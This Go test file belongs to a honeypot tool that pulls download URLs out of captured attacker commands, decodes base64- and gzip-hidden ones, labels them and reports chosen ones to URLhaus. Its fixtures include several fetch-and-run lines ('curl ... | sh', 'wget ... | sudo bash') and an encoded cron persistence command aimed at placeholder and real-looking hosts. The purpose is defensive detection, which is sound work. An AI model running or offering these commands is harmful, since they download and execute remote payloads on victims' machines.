package main

import (
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestShareableURLs(t *testing.T) {
	for _, u := range []string{"http://94.102.61.22/b/amd64", "https://cdn.evil.example/x.sh", "http://1.2.3.4:81/i"} {
		if !shareable(u) {
			t.Fatalf("%s should be shareable", u)
		}
	}
	for _, u := range []string{"ftp://x/y", "http://x/", "not a url", "http://"} {
		if shareable(u) {
			t.Fatalf("%s should not be shareable", u)
		}
	}
}

// fakeURLhaus records every submission, and answers lookups: whatever has
// "known" in it is on the list.
func fakeURLhaus(t *testing.T) (sent, looked *[]string) {
	sent, looked = &[]string{}, &[]string{}
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Header.Get("Auth-Key") != "k3y" {
			w.WriteHeader(401)
			return
		}
		if r.URL.Path == "/v1/url/" {
			u := r.PostFormValue("url")
			*looked = append(*looked, u)
			switch {
			case strings.Contains(u, "known"):
				io.WriteString(w, `{"query_status":"ok","url_status":"online","payloads":[{"signature":null},{"signature":"Mirai"}]}`)
			case strings.Contains(u, "broken"):
				w.WriteHeader(502)
			default:
				io.WriteString(w, `{"query_status":"no_results"}`)
			}
			return
		}
		b, _ := io.ReadAll(r.Body)
		if r.Header.Get("Content-Type") != "application/json" {
			w.WriteHeader(400)
			return
		}
		*sent = append(*sent, string(b))
		io.WriteString(w, "thank you")
	}))
	t.Cleanup(srv.Close)
	t.Setenv("URLHAUS_URL", srv.URL+"/api/")
	t.Setenv("URLHAUS_API", srv.URL+"/v1/")
	return
}

func urlBrain(t *testing.T, ip string, cmds ...string) *brain {
	b := testBrain(t)
	b.cfg.URLhausKey = "k3y"
	b.mu.Lock()
	defer b.mu.Unlock()
	for _, c := range cmds {
		b.bestCommand(ip, c, false)
		b.seeURLs("ssh", ip, c)
	}
	return b
}

func urlRow(t *testing.T, b *brain, ip, u string) urlView {
	t.Helper()
	b.mu.Lock()
	defer b.mu.Unlock()
	for _, v := range b.urlViews(b.findProfile(ip)) {
		if v.URL == u {
			return v
		}
	}
	t.Fatalf("%s is not in the dossier: %v", u, b.findProfile(ip).URLs)
	return urlView{}
}

func TestShareableNeedsAPublicHost(t *testing.T) {
	for _, u := range []string{"http://192.0.2.1/a", "http://10.0.0.1/a", "http://[::1]/a", "http://router/a", "http://100.64.0.1/a"} {
		if shareable(u) {
			t.Errorf("%s must not be sent", u)
		}
	}
}

// Seeing a download URL, or opening the dossier, must never send anything.
func TestURLhausNeverAutomatic(t *testing.T) {
	sent, looked := fakeURLhaus(t)
	b := urlBrain(t, "9.9.9.9", "wget -t 1 http://94.102.61.22/b/amd64")
	urlRow(t, b, "9.9.9.9", "http://94.102.61.22/b/amd64")
	if len(*sent)+len(*looked) != 0 {
		t.Fatalf("asked without a click: %v %v", *sent, *looked)
	}
}

func TestURLsUnderEncoding(t *testing.T) {
	hid := "http://94.102.61.22/k7mote/a.sh"
	b := urlBrain(t, "9.9.9.9", "*/2 * * * * root echo "+b64("curl -fsSL "+hid+" | sh")+" | base64 -d | sh", "echo "+b64(gz("wget -q http://94.102.61.22/z.sh"))+" | base64 -d | gunzip | sh")
	if v := urlRow(t, b, "9.9.9.9", hid); !v.Hidden || v.Label != "suspicious" || !v.CanSend {
		t.Errorf("%+v", v)
	}
	if v := urlRow(t, b, "9.9.9.9", "http://94.102.61.22/z.sh"); !v.Hidden {
		t.Errorf("two layers: %+v", v)
	}
	b.mu.Lock()
	defer b.mu.Unlock()
	b.seeURLs("redis", "9.9.9.8", "payload echo "+b64("cd1 http://94.102.61.22/b.sh")+"|base64 -d|bash|bash")
	if v := b.urlViews(b.findProfile("9.9.9.8")); len(v) != 1 || !v[0].Hidden || v[0].Label != "suspicious" {
		t.Errorf("another trap: %+v", v)
	}
	b.seeURLs("smtp", "9.9.9.7", "buy now http://shop.example.com/offer")
	b.seeURLs("ssh", "9.9.9.7", "curl http://10.0.0.1/a; curl http://localhost/b")
	if p := b.findProfile("9.9.9.7"); p != nil && len(p.URLs) != 0 {
		t.Errorf("spam and our own addresses are no downloads: %v", p.URLs)
	}
}

func TestURLRuns(t *testing.T) {
	const u = "http://cdn.example.com/k/a.sh"
	for cmd, want := range map[string]bool{
		"curl -s " + u + " | sh":                           true,
		"wget -qO- " + u + " | sudo bash":                  true,
		"wget " + u + "; chmod +x a.sh; ./a.sh":            true,
		"cd /tmp && wget " + u + " -O .x && sh .x":         true,
		"bash -c \"$(curl -fsSL " + u + ")\"":              true,
		"bash <(curl -s " + u + ")":                        true,
		"wget " + u:                                        false,
		"curl " + u + "; wget http://94.102.61.22/b; sh b": false,
		"curl -s " + u + " | grep -c sh":                   false,
		"ls | sh; curl " + u:                               false,
	} {
		if urlRuns(cmd, u) != want {
			t.Errorf("%q: %v", cmd, !want)
		}
	}
}

func TestURLLabels(t *testing.T) {
	fakeURLhaus(t)
	b := urlBrain(t, "9.9.9.9",
		"curl http://cdn.example.com/known.sh | sh", "wget http://cdn.example.com/x.bin", "wget http://94.102.61.22/x",
		"curl https://raw.githubusercontent.com/a/b/i.sh | sh", "wget http://cdn.example.com/two.sh", "sh two.sh", "wget http://cdn.example.com/broken")
	err := b.checkURLhaus(context.Background(), "9.9.9.9")
	if err == nil {
		t.Error("one lookup failed, and nobody says it")
	}
	for u, want := range map[string]string{
		"http://cdn.example.com/known.sh": "malware", "http://cdn.example.com/x.bin": "unclear", "http://94.102.61.22/x": "suspicious",
		"https://raw.githubusercontent.com/a/b/i.sh": "unclear", "http://cdn.example.com/two.sh": "suspicious", "http://cdn.example.com/broken": "unclear",
	} {
		if v := urlRow(t, b, "9.9.9.9", u); v.Label != want || v.Why == "" {
			t.Errorf("%s: %+v, want %s", u, v, want)
		}
	}
	if v := urlRow(t, b, "9.9.9.9", "http://cdn.example.com/known.sh"); v.CanSend || !strings.Contains(v.Why, "Mirai") {
		t.Errorf("already listed: %+v", v)
	}
	if v := urlRow(t, b, "9.9.9.9", "http://cdn.example.com/broken"); !strings.Contains(v.Why, "not checked") {
		t.Errorf("a failed lookup looks like a clean one: %+v", v)
	}
	if v := urlRow(t, b, "9.9.9.9", "http://cdn.example.com/x.bin"); !strings.Contains(v.Why, "does not prove it is safe") {
		t.Errorf("%+v", v)
	}
	b.cfg.URLhausKey = ""
	if b.checkURLhaus(context.Background(), "9.9.9.9") == nil {
		t.Error("a lookup without a key")
	}
}

func TestURLhausSendsOnlyTheChosen(t *testing.T) {
	sent, _ := fakeURLhaus(t)
	one, two := "http://94.102.61.22/a", "http://94.102.61.22/b"
	b := urlBrain(t, "9.9.9.9", "wget "+one+"; wget "+two)
	for _, urls := range [][]string{nil, {"http://94.102.61.22/never-seen"}} {
		if _, _, err := b.reportURLhaus("9.9.9.9", urls); err == nil || len(*sent) != 0 {
			t.Fatalf("%v: sent %v", urls, *sent)
		}
	}
	done, said, err := b.reportURLhaus("9.9.9.9", []string{two})
	if err != nil || len(done) != 1 || len(*sent) != 1 || said != "thank you" {
		t.Fatal(done, said, err)
	}
	var q struct {
		Anonymous  string
		Submission []struct{ URL, Threat string }
	}
	if json.Unmarshal([]byte((*sent)[0]), &q) != nil || q.Anonymous != "1" || len(q.Submission) != 1 || q.Submission[0].URL != two || q.Submission[0].Threat != "malware_download" {
		t.Fatalf("%s", (*sent)[0])
	}
	if strings.Contains((*sent)[0], "9.9.9.9") {
		t.Error("the attacker's address went out too")
	}
	if _, _, err := b.reportURLhaus("9.9.9.9", []string{two}); err == nil || len(*sent) != 1 {
		t.Error("sent twice")
	}
	if v := urlRow(t, b, "9.9.9.9", two); v.Sent == "" || v.CanSend {
		t.Errorf("%+v", v)
	}
	b.mu.Lock()
	n := 0
	for _, e := range b.S.Feed {
		if e.Kind == "report" && strings.Contains(e.Msg, "URLhaus") {
			n++
		}
	}
	b.mu.Unlock()
	if n != 1 {
		t.Errorf("%d report events", n)
	}
	b.cfg.URLhausDaily = 1
	if _, _, err := b.reportURLhaus("9.9.9.9", []string{one}); err == nil {
		t.Error("over the daily cap")
	}
	b.cfg.URLhausDaily, b.cfg.URLhausKey = 100, "wrong"
	if _, _, err := b.reportURLhaus("9.9.9.9", []string{one}); err == nil || urlRow(t, b, "9.9.9.9", one).Sent != "" {
		t.Error("refused by URLhaus, but marked as sent")
	}
}

func TestURLInfoIsBounded(t *testing.T) {
	b := testBrain(t)
	b.mu.Lock()
	defer b.mu.Unlock()
	for i := range urlInfoMax + 50 {
		b.seeURLs("ssh", fmt.Sprintf("9.9.%d.%d", i/250, i%250), fmt.Sprintf("wget http://94.102.61.22/f%d", i))
	}
	if n := len(b.S.URLInfo); n > urlInfoMax {
		t.Errorf("%d", n)
	}
}

func TestURLsFromOldLogs(t *testing.T) {
	b := testBrain(t)
	dir := t.TempDir()
	b.cfg.BeelzebubLog, b.cfg.LuresLog = filepath.Join(dir, "shell.log"), ""
	hid := "http://94.102.61.22/old.sh"
	os.WriteFile(b.cfg.BeelzebubLog, []byte(labShellLine(labT0, "9.9.9.9", "echo "+b64("curl "+hid+" | sh")+" | base64 -d | sh")+
		labShellLine(labT0, "9.9.9.1", "wget http://94.102.61.22/other")), 0o640)
	b.mu.Lock()
	b.profile("9.9.9.9")
	b.mu.Unlock()
	b.oldURLs()
	if v := urlRow(t, b, "9.9.9.9", hid); !v.Hidden {
		t.Errorf("%+v", v)
	}
	b.mu.Lock()
	defer b.mu.Unlock()
	if b.findProfile("9.9.9.1") != nil {
		t.Error("a forgotten attacker came back")
	}
}

func TestURLhausRouteNeedsPostAndHeader(t *testing.T) {
	b := testBrain(t)
	b.cfg.DashPass = "pw"
	h := b.routes()
	for _, path := range []string{"/api/urlhaus", "/api/urlhaus/check"} {
		for _, method := range []string{"GET", "POST"} {
			r := httptest.NewRequest(method, path, strings.NewReader("{}"))
			w := httptest.NewRecorder()
			h.ServeHTTP(w, r)
			if w.Code != http.StatusUnauthorized {
				t.Errorf("%s %s without a password: %d", method, path, w.Code)
			}
			r = httptest.NewRequest(method, path, strings.NewReader("{}"))
			r.SetBasicAuth("admin", "pw")
			w = httptest.NewRecorder()
			h.ServeHTTP(w, r)
			if w.Code != http.StatusMethodNotAllowed {
				t.Errorf("%s %s without X-Atlas: %d", method, path, w.Code)
			}
		}
	}
}
